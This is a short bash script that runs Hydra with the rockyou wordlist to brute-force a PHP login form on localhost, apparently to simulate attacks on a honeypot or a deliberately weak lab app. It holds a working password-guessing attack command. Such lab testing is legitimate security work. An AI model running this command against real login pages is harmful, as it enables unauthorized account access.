#!/bin/bash

# URL where the index.php is hosted
TARGET_URL="http://localhost/index.php"

# Run Hydra to simulate brute force attacks on the PHP login page
hydra -l honeypot_user -P /usr/share/wordlists/rockyou.txt localhost http-post-form "/index.php:username=^USER^&password=^PASS^&Login=Login:H=Cookie: security=low; PHPSESSID=7rgfq0q4032b7kbdd0b0d1cgel:Login failed! Invalid username or password." -V
